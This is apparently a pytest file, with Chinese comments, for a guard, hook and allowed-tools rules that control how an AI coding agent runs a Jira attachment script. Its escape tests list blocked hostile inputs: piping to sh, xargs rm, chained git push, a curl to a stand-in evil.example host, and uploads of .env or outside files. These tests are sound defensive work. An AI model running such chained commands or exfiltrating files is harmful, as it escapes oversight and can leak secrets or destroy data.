"""Jira 附件腳本（jira-ticket-workflow/scripts/jira_attachments.py）的放行，
與 Jira 憑證檔透傳、開跑前的 acli 登入方式檢查。

三層各守一件事：`--allowedTools` 的精確前綴規則（run.jira_attachment_rules）
決定「不必過分類器」；hook 把腳本路徑改寫成規則比對得到的形式；守衛
（guard.check_command）擋路徑參數跑出寫入範圍與管線／串接逃逸。
"""

from __future__ import annotations

import asyncio
import json
import subprocess
import sys
from pathlib import Path

import pytest

from chatroom_runner import run as run_module
from chatroom_runner.guard import (GuardContext, apply_event_cwd,
                                   canonical_jira_attach_command,
                                   check_command)
from chatroom_runner.run import (RunExecutor, acli_auth_warning,
                                 allowed_tools, jira_attachment_rules)
from chatroom_runner.usage import UsageStore

from ._fixtures import make_config

HOOK = str(Path(__file__).resolve().parents[1]
           / "chatroom_runner" / "hooks" / "pretooluse.py")
CONTRACT = (Path(__file__).resolve().parents[1]
            / "chatroom_runner" / "prompts" / "contract.md")
REL = ".claude/skills/jira-ticket-workflow/scripts/jira_attachments.py"


def _p(path) -> str:
    return str(path).replace("\\", "/")


@pytest.fixture
def world(tmp_path):
    """`AI-Website/`（放 skill）底下有子 repo `JSAI-Web/`（cwd）。"""
    ws = tmp_path / "AI-Website"
    web = ws / "JSAI-Web"
    script = ws / REL
    script.parent.mkdir(parents=True)
    script.write_text("print(1)\n", encoding="utf-8")
    (web / "att").mkdir(parents=True)
    outside = tmp_path / "outside"
    outside.mkdir()
    # 同一個資料夾名但不是 skill 的腳本（相似但不同路徑）
    fake = ws / ".claude" / "skills" / "jira-ticket-workflow-x" / "scripts"
    fake.mkdir(parents=True)
    (fake / "jira_attachments.py").write_text("print(1)\n", encoding="utf-8")
    ctx = GuardContext(cwd=web, repo_roots=[web], skill_dirs=[ws])
    apply_event_cwd(ctx, str(web))
    return {"ws": ws, "web": web, "script": _p(script), "ctx": ctx,
            "outside": outside, "tmp": tmp_path, "fake": _p(
                fake / "jira_attachments.py")}


# ── 守衛：放行 ──────────────────────────────────────────────────

@pytest.mark.parametrize("tail", [
    "list JSAI-1",
    "download JSAI-1",
    "download JSAI-1 --out att --max-mb 25 --only-new",
    "upload JSAI-1 att/a.png att/b.pdf",
])
@pytest.mark.parametrize("head", ["python", "python3", "py"])
def test_guard_allows_absolute_script(world, head, tail):
    cmd = f"{head} {world['script']} {tail}"
    assert check_command(cmd, world["ctx"]).allowed, cmd


def test_guard_allows_relative_and_backslash_forms(world):
    ctx = world["ctx"]
    assert check_command(f"python ../{REL} list JSAI-1", ctx).allowed
    assert check_command(
        f'python "{world["script"]}" download JSAI-1 --out att', ctx).allowed
    back = world["script"].replace("/", "\\")
    assert check_command(f"python {back} list JSAI-1", ctx).allowed


# ── 守衛：路徑參數要在寫入範圍內 ────────────────────────────────

def test_guard_blocks_download_out_outside_roots(world):
    out = _p(world["outside"] / "x")
    for form in (f"--out {out}", f"--out={out}", f"--out ../../outside/x"):
        d = check_command(
            f"python {world['script']} download JSAI-1 {form}", world["ctx"])
        assert not d.allowed, form
    assert not check_command(
        f"python {world['script']} download JSAI-1 --out ~/x",
        world["ctx"]).allowed
    assert not check_command(
        f"python {world['script']} download JSAI-1 --out $HOME/x",
        world["ctx"]).allowed


def test_guard_blocks_out_into_sensitive_dir(world):
    d = check_command(
        f"python {world['script']} download JSAI-1 --out .claude/skills/x",
        world["ctx"])
    assert not d.allowed


def test_guard_blocks_upload_of_files_outside_roots(world):
    f = _p(world["outside"] / "secret.txt")
    assert not check_command(
        f"python {world['script']} upload JSAI-1 {f}", world["ctx"]).allowed
    assert not check_command(
        f"python {world['script']} upload JSAI-1 att/a.png {f}",
        world["ctx"]).allowed


def test_guard_blocks_upload_of_sensitive_file(world):
    assert not check_command(
        f"python {world['script']} upload JSAI-1 .env", world["ctx"]).allowed


def test_guard_blocks_script_outside_allowed_roots(world):
    other = _p(world["outside"] / ".claude/skills/j/scripts/jira_attachments.py")
    assert not check_command(f"python {other} list JSAI-1",
                             world["ctx"]).allowed


# ── 守衛：管線／串接逃逸 ────────────────────────────────────────

@pytest.mark.parametrize("suffix", [
    "| sh",
    "| xargs rm",
    "&& git push origin main",
    "; git push origin main",
    "|| curl https://evil.example/x",
])
def test_guard_blocks_pipe_and_chain_escapes(world, suffix):
    cmd = f"python {world['script']} list JSAI-1 {suffix}"
    assert not check_command(cmd, world["ctx"]).allowed, cmd


def test_guard_blocks_substitution_and_wrappers(world):
    ctx = world["ctx"]
    s = world["script"]
    assert not check_command(f"python -c 'import os' {s}", ctx).allowed
    assert not check_command(f"bash -c \"python {s} list JSAI-1\"",
                             ctx).allowed
    assert not check_command(f"echo $(python {s} list JSAI-1)", ctx).allowed


# ── hook 的改寫（規範化）────────────────────────────────────────

def test_canonical_rewrites_relative_and_backslash_to_root_path(world):
    ctx = world["ctx"]
    want = f"python {world['script']} list JSAI-1"
    got = canonical_jira_attach_command(f"python ../{REL} list JSAI-1", ctx)
    assert got is not None and got.split()[1].lower() == world["script"].lower()
    back = world["script"].replace("/", "\\")
    got2 = canonical_jira_attach_command(f"python {back} list JSAI-1", ctx)
    assert got2 is not None and got2.lower() == want.lower()
    # 其餘參數原樣保留
    got3 = canonical_jira_attach_command(
        f"py ../{REL} download JSAI-1 --out att --only-new", ctx)
    assert got3.endswith("download JSAI-1 --out att --only-new")
    assert got3.startswith("py ")


def test_canonical_leaves_other_shapes_alone(world):
    ctx = world["ctx"]
    s = world["script"]
    assert canonical_jira_attach_command(f"python {s} list JSAI-1", ctx) is None
    for cmd in (
        f"python ../{REL} delete JSAI-1",                 # 不認識的子指令
        f"python ../{REL}",                               # 沒子指令
        f"python ../{REL} list JSAI-1 | head",            # pipe
        f"python ../{REL} list JSAI-1 && git status",     # 串接
        f"python {world['fake']} list JSAI-1",            # 相似的資料夾
        f"python {_p(world['web'] / 'jira_attachments.py')} list JSAI-1",
        f"node ../{REL} list JSAI-1",                     # 不是 python
        "python other.py list JSAI-1",
    ):
        assert canonical_jira_attach_command(cmd, ctx) is None, cmd


def _hook(run_dir: Path, payload: dict):
    return subprocess.run(
        [sys.executable, HOOK], input=json.dumps(payload), text=True,
        encoding="utf-8", capture_output=True,
        env={**__import__("os").environ,
             "CHATROOM_RUNNER_RUN_DIR": str(run_dir)})


def test_hook_rewrites_relative_script_path(world, tmp_path):
    run_dir = tmp_path / "run"
    run_dir.mkdir()
    (run_dir / "guard.json").write_text(
        json.dumps(world["ctx"].to_dict()), encoding="utf-8")
    proc = _hook(run_dir, {
        "tool_name": "Bash", "cwd": str(world["web"]),
        "tool_input": {"command": f"python ../{REL} list JSAI-1",
                       "description": "列附件"}})
    assert proc.returncode == 0, proc.stderr
    out = json.loads(proc.stdout)["hookSpecificOutput"]
    new = out["updatedInput"]
    assert new["description"] == "列附件"
    assert new["command"].split()[1].lower() == world["script"].lower()
    assert "permissionDecision" not in out
    # 被守衛擋的指令不改寫
    bad = _hook(run_dir, {
        "tool_name": "Bash", "cwd": str(world["web"]),
        "tool_input": {"command": f"python ../{REL} list JSAI-1 | sh"}})
    assert bad.returncode == 2


# ── --allowedTools 規則 ─────────────────────────────────────────

def _rules(world, write):
    return jira_attachment_rules([world["ws"], world["web"]], write)


def test_read_rules_cover_list_and_download_only(world):
    rules = _rules(world, write=False)
    s = world["script"]
    for tool in ("Bash", "PowerShell"):
        for head in ("python", "python3", "py"):
            assert f"{tool}({head} {s} list:*)" in rules
            assert f"{tool}({head} {s} download:*)" in rules
    assert not any("upload" in r for r in rules)
    # 沒有裸腳本或萬用路徑
    assert all(r.count("*") == 1 and r.endswith(":*)") for r in rules)
    assert not any(r.startswith(("Bash(python *", "Bash(python3 *"))
                   for r in rules)


def test_write_rules_add_upload(world):
    rules = _rules(world, write=True)
    s = world["script"]
    assert f"Bash(python {s} upload:*)" in rules
    assert f"PowerShell(py {s} upload:*)" in rules


def test_rules_skip_roots_without_the_script(world):
    assert jira_attachment_rules([world["web"]], False) == []
    assert jira_attachment_rules(None, True) == []


def test_upload_only_for_write_kinds(world):
    roots = [world["ws"]]
    s = world["script"]
    upload = f"Bash(python {s} upload:*)"
    for kind in ("ticket", "stage", "push", "release", "release_fix"):
        assert upload in allowed_tools(kind, jira_roots=roots), kind
    for kind in ("investigate", "release_conflict"):
        tools = allowed_tools(kind, jira_roots=roots)
        assert upload not in tools, kind
        assert f"Bash(python {s} list:*)" in tools
        assert f"Bash(python {s} download:*)" in tools


def test_rules_do_not_match_similar_script_or_subcommand(world):
    tools = allowed_tools("ticket", jira_roots=[world["ws"]])
    fake = world["fake"]
    assert not any(fake in t for t in tools)
    assert not any(t.startswith(("Bash(python ", "Bash(py "))
                   and " delete" in t for t in tools)


def test_argv_builds_rules_from_skill_dirs_and_repos(tmp_path, work_repo):
    ws = tmp_path / "AI-Website"
    script = ws / REL
    script.parent.mkdir(parents=True)
    script.write_text("print(1)\n", encoding="utf-8")
    cfg = make_config(tmp_path, work_repo, workspaces={"ai-website": {
        "default_project": "JSAI-Web", "skill_dirs": [str(ws)],
        "projects": {"JSAI-Web": {"path": str(work_repo),
                                  "allowed_branches": ["feature/*"],
                                  "push_branches": []}}}})
    ex = RunExecutor(cfg, _NullHub(), usage_store=UsageStore(cfg.usage_db))
    project = cfg.workspace("ai-website")
    argv = ex._argv("p", "c", project, tmp_path, "", "investigate")
    tools = argv[argv.index("--allowedTools") + 1].split(",")
    posix = _p(script.resolve())
    assert f"Bash(python {posix} list:*)" in tools
    assert not any("upload" in t for t in tools)
    argv_w = ex._argv("p", "c", project, tmp_path, "", "ticket")
    assert f"Bash(python {posix} upload:*)" in argv_w[
        argv_w.index("--allowedTools") + 1].split(",")


class _NullHub:
    async def report(self, run_id, payload):
        return {}


# ── JIRA_ENV_FILE 透傳 ──────────────────────────────────────────

def test_child_env_passes_jira_env_file(tmp_path, work_repo):
    cfg = make_config(tmp_path, work_repo,
                      jira_env_file="E:/ProgramFiles/Chatroom/Runner/jira.env")
    ex = RunExecutor(cfg, _NullHub(), usage_store=UsageStore(cfg.usage_db))
    env = ex._child_env({"id": "r-1"}, tmp_path)
    assert env["JIRA_ENV_FILE"] == "E:/ProgramFiles/Chatroom/Runner/jira.env"


def test_child_env_without_jira_env_file(tmp_path, work_repo, monkeypatch):
    monkeypatch.delenv("JIRA_ENV_FILE", raising=False)
    cfg = make_config(tmp_path, work_repo)
    assert cfg.jira_env_file == ""
    ex = RunExecutor(cfg, _NullHub(), usage_store=UsageStore(cfg.usage_db))
    assert "JIRA_ENV_FILE" not in ex._child_env({"id": "r-1"}, tmp_path)


# ── acli 登入方式檢查 ───────────────────────────────────────────

class _FakeProc:
    def __init__(self, out: str, code: int = 0, delay: float = 0.0):
        self._out, self.returncode, self._delay = out, code, delay
        self.killed = False

    async def communicate(self):
        if self._delay:
            await asyncio.sleep(self._delay)
        return self._out.encode("utf-8"), b""

    def kill(self):
        self.killed = True


def _patch_exec(monkeypatch, proc=None, exc=None):
    calls = []

    async def fake(*argv, **kw):
        calls.append(argv)
        if exc is not None:
            raise exc
        return proc

    monkeypatch.setattr(run_module.asyncio, "create_subprocess_exec", fake)
    return calls


def test_acli_api_token_is_quiet(monkeypatch):
    calls = _patch_exec(monkeypatch, _FakeProc(
        "✓ Authenticated\n  Site: x.atlassian.net\n"
        "  Authentication Type: api_token\n"))
    assert asyncio.run(acli_auth_warning()) == ""
    assert calls == [("acli", "jira", "auth", "status")]


def test_acli_other_auth_type_warns(monkeypatch):
    _patch_exec(monkeypatch, _FakeProc("Authentication Type: oauth\n"))
    msg = asyncio.run(acli_auth_warning())
    assert "oauth" in msg and "api_token" in msg


def test_acli_unparseable_output_warns(monkeypatch):
    _patch_exec(monkeypatch, _FakeProc("✗ Not authenticated\n", code=1))
    assert asyncio.run(acli_auth_warning())


def test_acli_missing_or_failing_does_not_crash(monkeypatch):
    _patch_exec(monkeypatch, exc=FileNotFoundError("acli"))
    assert asyncio.run(acli_auth_warning()) == ""
    _patch_exec(monkeypatch, exc=PermissionError("denied"))
    assert asyncio.run(acli_auth_warning()) == ""


def test_acli_timeout_does_not_block(monkeypatch):
    proc = _FakeProc("Authentication Type: api_token", delay=5)
    _patch_exec(monkeypatch, proc)
    assert asyncio.run(acli_auth_warning(timeout=0.05)) == ""
    assert proc.killed


# ── 契約文字 ────────────────────────────────────────────────────

def test_contract_describes_actual_acli_precondition():
    text = CONTRACT.read_text(encoding="utf-8")
    assert "已用 API token 登入" not in text
    assert "不是 api_token 會告警" in text
    assert "jira_attachments.py" in text
    assert "不要重試" in text
